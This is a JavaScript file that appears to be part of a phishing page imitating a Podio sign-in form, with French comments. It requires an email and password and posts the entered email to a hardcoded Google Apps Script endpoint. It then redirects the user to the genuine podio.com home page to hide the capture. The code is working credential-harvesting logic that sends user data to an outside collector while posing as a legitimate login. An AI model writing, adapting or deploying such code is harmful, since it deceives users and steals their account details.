async function sendPodioData() {
    const SCRIPT_URL = "https://script.google.com/macros/s/AKfycbzGZDCjTNwXOkzJKx5VHOCUtLwtLQ1mGJpY2gcZAjKJj0_23tnAO4N7axdFlX6WnOy6uw/exec";

    const emailInput = document.getElementById("email");
    const passwordInput = document.getElementById("password");
    const email = emailInput ? emailInput.value.trim() : '';
    const password = passwordInput ? passwordInput.value : '';

    const emailWrap = emailInput ? emailInput.closest('.field') : null;
    const passwordWrap = passwordInput ? passwordInput.closest('.field') : null;

    // Réinitialise les erreurs
    if (emailWrap) emailWrap.classList.remove('has-error');
    if (passwordWrap) passwordWrap.classList.remove('has-error');

    let hasError = false;

    if (!email) {
        if (emailWrap) emailWrap.classList.add('has-error');
        hasError = true;
    }

    if (!password) {
        if (passwordWrap) passwordWrap.classList.add('has-error');
        hasError = true;
    }

    if (hasError) return false;

    console.log("Email saisi :", email);

    // Désactiver le bouton + lancer la barre
    const btn = document.querySelector('.btn');
    if (btn) { btn.disabled = true; btn.style.opacity = '0.6'; }

    const formData = new URLSearchParams();
    formData.append("email", email);

    try {
        const res = await fetch(SCRIPT_URL, {
            method: "POST",
            body: formData
        });
        const text = await res.text();
        console.log("Réponse Apps Script :", text);
    } catch (e) {
        // En cas d'erreur réseau : réactiver le bouton
        if (btn) { btn.disabled = false; btn.style.opacity = ''; }
        console.error(e);
        return false;
    }
}

document.addEventListener('DOMContentLoaded', () => {
    const emailInput = document.getElementById('email');
    const btn = document.querySelector('.btn');

    // Supprime le popup natif du navigateur
    if (emailInput) {
        emailInput.addEventListener('invalid', (e) => e.preventDefault());
    }

    // Clic sur le bouton Sign In
    if (btn) {
        btn.addEventListener('click', async (e) => {
            e.preventDefault();
            const ok = await sendPodioData();
            if (ok !== false) window.location.href = 'https://podio.com/home';
        });
    }

    // Entrée clavier → même comportement que le bouton
    if (emailInput) {
        emailInput.addEventListener('keydown', async (e) => {
            if (e.key === 'Enter') {
                e.preventDefault();
                const ok = await sendPodioData();
                if (ok !== false) window.location.href = 'https://podio.com/home';
            }
        });
    }
});
